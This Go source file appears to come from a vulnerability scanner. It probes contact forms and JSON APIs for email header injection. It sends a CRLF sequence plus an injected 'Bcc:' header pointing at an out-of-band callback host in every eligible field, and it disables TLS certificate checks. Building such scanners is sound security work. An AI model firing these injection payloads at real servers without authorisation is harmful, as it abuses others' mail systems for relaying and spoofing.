// Package emailinject tests for CWE-93 email/SMTP header injection: a
// contact-form/feedback/share/notify-shaped field (name, email, subject
// -- not just the obvious "email" field; a mail()-style call commonly
// concatenates ANY of these into an outgoing message's headers
// unsanitized) that accepts a literal CRLF sequence followed by an
// additional header line (classically "Bcc: ...") lets an attacker make
// the application's own outgoing email relay a copy to an arbitrary
// address, spoof its From/Reply-To, or inject arbitrary other headers.
// This is the generic version of a real, repeatedly-disclosed bug class
// (the WPForms WordPress plugin's own 2026 Bcc-header-injection
// advisory describes exactly this outcome), not tied to any one app.
// emailsec.go, elsewhere in this project, is unrelated -- that package
// is pure DNS-record hygiene (SPF/DMARC), not this.
//
// THE FALSE-POSITIVE PROBLEM THIS PACKAGE IS BUILT AROUND: there is no
// reliable, generic, content-based signal that a header injection
// actually reached a real outgoing email -- an HTTP response to a
// contact-form submission almost never echoes anything about whatever
// message got queued/sent server-side. The only honest confirmation is
// a REAL observed interaction: the injected Bcc header's own address is
// given a domain pointing at a fresh, externally-observable OOB
// callback host (the SAME internal/oob.Confirmer every other
// OOB-requiring technique in this project already uses -- ssrf/
// log4shell/wpxmlrpc/xxe/cmdinjection), and Burp Collaborator's own
// SMTP-capture support (added to Burp Professional specifically for
// this exact vulnerability class, per PortSwigger's own 1.7.12 release
// notes) is what actually receives the resulting real SMTP delivery
// ATTEMPT. A finding is NEVER produced from a weaker/heuristic signal
// here -- only ever from a real observed interaction, the identical
// design ssrf.testBlindOOB/xxe's/cmdinjection's own blind-OOB
// techniques already use. Only ever attempted when a confirmer is
// actually configured (no Burp Collaborator running is the common
// case, and means this package does nothing at all).
//
// Every eligible field on a candidate form/endpoint carries the payload
// in the SAME submission (one Confirm call, not one per field) --
// Burp Collaborator's own interaction wait is tens of seconds long, so
// testing fields one at a time would multiply that cost per form for no
// real benefit: the remediation (stop concatenating unsanitized input
// into mail headers) is the same regardless of which exact field is the
// injection point, and a confirmed interaction already proves SOME
// field on this submission is vulnerable. The finding says this
// honestly and names every field that carried the payload, rather than
// claiming to have isolated the exact one.
package emailinject

import (
	"context"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"time"

	"bbtool/internal/htmlform"
	"bbtool/internal/httpproxy"
	"bbtool/internal/modules/apischema"
	"bbtool/internal/oob"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const SeverityCritical = "critical"

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

// candidateWordRe matches a path/field-name substring suggesting this
// form/endpoint's submission results in an outgoing email -- deliberately
// narrower than a bare "message"/"comment" match (a generic blog-
// comment feature rarely emails anyone), but doesn't need to be overly
// conservative either: a wrongly-selected candidate costs a few wasted
// requests, never a false finding, since confirmation below is 100%
// real-OOB-interaction-based (see package doc comment).
var candidateWordRe = regexp.MustCompile(`(?i)contact|feedback|support|enquiry|inquiry|subscribe|newsletter|share|invite|notify|notification`)

// IsCandidateForm reports whether form's action/field names suggest its
// submission results in an outgoing email.
func IsCandidateForm(form htmlform.Form) bool {
	haystack := strings.ToLower(form.Action)
	for _, in := range form.Inputs {
		haystack += " " + strings.ToLower(in.Name)
	}
	return candidateWordRe.MatchString(haystack)
}

// IsCandidateEndpoint is IsCandidateForm's apischema.Endpoint
// counterpart.
func IsCandidateEndpoint(path string, bodyFieldNames []string) bool {
	haystack := strings.ToLower(path)
	for _, name := range bodyFieldNames {
		haystack += " " + strings.ToLower(name)
	}
	return candidateWordRe.MatchString(haystack)
}

// bccPayload builds the classic CRLF+Bcc email-header-injection payload
// (see package doc comment): host is a fresh, externally-observable OOB
// callback host, embedded as the injected Bcc address's own domain, so
// a vulnerable mail()-style call that relays the resulting extra header
// line causes a REAL outbound SMTP delivery ATTEMPT to it.
func bccPayload(host string) string {
	return "bbtool\r\nBcc: bbtool-test@" + host
}

func newClient(ctx context.Context) *http.Client {
	transport := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	httpproxy.Apply(ctx, transport)
	return &http.Client{Timeout: 20 * time.Second, Transport: ratelimit.WrapTransport(ctx, transport)}
}

// Test attempts the technique above against form (found at pageURL),
// injecting bccPayload into every eligible field at once. See package
// doc comment for the single-submission-per-form design and the
// confirmer==nil / negative-result behavior.
func Test(ctx context.Context, client *http.Client, pageURL string, form htmlform.Form, confirmer oob.Confirmer, onAttempt func(string)) *Finding {
	if confirmer == nil || !IsCandidateForm(form) {
		return nil
	}
	if client == nil {
		client = newClient(ctx)
	}
	actionURL, err := form.ResolveAction(pageURL)
	if err != nil {
		actionURL = pageURL
	}
	method := strings.ToUpper(strings.TrimSpace(form.Method))
	if method == "" {
		method = http.MethodPost
	}

	var injectedFields []string
	for _, in := range form.Inputs {
		if in.Type == "submit" || in.Type == "button" || in.Type == "file" || in.Type == "hidden" {
			continue
		}
		// Never invent a CRLF-injection attempt for a credential field --
		// same project-wide protection every other field-targeting
		// module uses (see htmlform.Input.IsCredentialField's own doc
		// comment): on an authenticated page this is routinely the
		// logged-in account's own pre-filled identity.
		if in.IsCredentialField() {
			continue
		}
		injectedFields = append(injectedFields, in.Name)
	}
	if len(injectedFields) == 0 {
		return nil
	}

	var rawReq string
	confirmed, detail, cerr := confirmer.Confirm(ctx, func(host string) error {
		payload := bccPayload(host)
		vals := url.Values{}
		for _, in := range form.Inputs {
			if in.Type == "submit" || in.Type == "button" {
				continue
			}
			if in.IsCredentialField() {
				vals.Set(in.Name, in.Value)
				continue
			}
			vals.Set(in.Name, payload)
		}
		if name, value, ok := form.SubmitFieldValue(); ok {
			vals.Set(name, value)
		}
		if onAttempt != nil {
			onAttempt("trying email/SMTP header-injection OOB callback at " + actionURL)
		}
		req, rerr := http.NewRequestWithContext(ctx, method, actionURL, strings.NewReader(vals.Encode()))
		if rerr != nil {
			return rerr
		}
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		rawReq = rawreq.Capture(req)
		resp, derr := client.Do(req)
		if derr != nil {
			return derr
		}
		resp.Body.Close()
		return nil
	})
	if cerr != nil || !confirmed {
		return nil
	}
	return &Finding{
		Title:    "Email/SMTP header injection confirmed via real OOB callback",
		Severity: SeverityCritical, Exploited: true,
		Description: fmt.Sprintf("Submitting %s with a CRLF sequence followed by an injected \"Bcc:\" header (pointing at an external, "+
			"attacker-controlled address) in every eligible field (%s) caused the server to actually attempt an outbound SMTP "+
			"delivery to that address -- confirmed via a real observed interaction, not a guess. This proves the application's own "+
			"outgoing-email code builds message headers by concatenating one of these fields' values unsanitized, letting an attacker "+
			"inject arbitrary additional headers (a Bcc/Cc to relay a copy elsewhere, a spoofed From/Reply-To, or an entirely "+
			"different message body). Manual follow-up is needed to pin down exactly WHICH field is the injection point, since every "+
			"eligible field carried the payload in this same submission.\n\nReal OOB interaction: %s",
			actionURL, strings.Join(injectedFields, ", "), detail),
		Evidence: detail,
		URL:      actionURL, RawRequest: rawReq,
	}
}

// TestAPIEndpoint is Test's apischema.Endpoint counterpart, for a
// contact/feedback/notify-shaped JSON API with no <form> element behind
// it at all.
func TestAPIEndpoint(ctx context.Context, client *http.Client, baseURL string, ep apischema.Endpoint, confirmer oob.Confirmer, onAttempt func(string)) *Finding {
	if confirmer == nil {
		return nil
	}
	method := strings.ToUpper(strings.TrimSpace(ep.Method))
	if method != http.MethodPost && method != http.MethodPut && method != http.MethodPatch {
		return nil
	}
	fullURL, err := apischema.ResolveURL(baseURL, ep)
	if err != nil {
		return nil
	}
	_, bodyTargets, _, baselineBody := apischema.BaselineParams(ep)
	if len(bodyTargets) == 0 || !IsCandidateEndpoint(ep.Path, bodyTargets) {
		return nil
	}
	targetSet := make(map[string]bool, len(bodyTargets))
	for _, t := range bodyTargets {
		targetSet[t] = true
	}

	var rawReq string
	confirmed, detail, cerr := confirmer.Confirm(ctx, func(host string) error {
		payload := bccPayload(host)
		body := make(map[string]any, len(baselineBody))
		for k, v := range baselineBody {
			if targetSet[k] {
				body[k] = payload
			} else {
				body[k] = v
			}
		}
		raw, merr := json.Marshal(body)
		if merr != nil {
			return merr
		}
		if onAttempt != nil {
			onAttempt("trying email/SMTP header-injection OOB callback at " + fullURL)
		}
		req, rerr := http.NewRequestWithContext(ctx, method, fullURL, strings.NewReader(string(raw)))
		if rerr != nil {
			return rerr
		}
		req.Header.Set("Content-Type", "application/json")
		rawReq = rawreq.Capture(req)
		resp, derr := client.Do(req)
		if derr != nil {
			return derr
		}
		resp.Body.Close()
		return nil
	})
	if cerr != nil || !confirmed {
		return nil
	}
	return &Finding{
		Title:    "Email/SMTP header injection confirmed via real OOB callback",
		Severity: SeverityCritical, Exploited: true,
		Description: fmt.Sprintf("Submitting %s %s with a CRLF sequence followed by an injected \"Bcc:\" header (pointing at an "+
			"external, attacker-controlled address) in every eligible JSON body field caused the server to actually attempt an "+
			"outbound SMTP delivery to that address -- confirmed via a real observed interaction, not a guess. This proves the "+
			"application's own outgoing-email code builds message headers by concatenating one of these fields' values unsanitized. "+
			"Manual follow-up is needed to pin down exactly WHICH field is the injection point.\n\nReal OOB interaction: %s",
			method, fullURL, detail),
		Evidence: detail,
		URL:      fullURL, RawRequest: rawReq,
	}
}
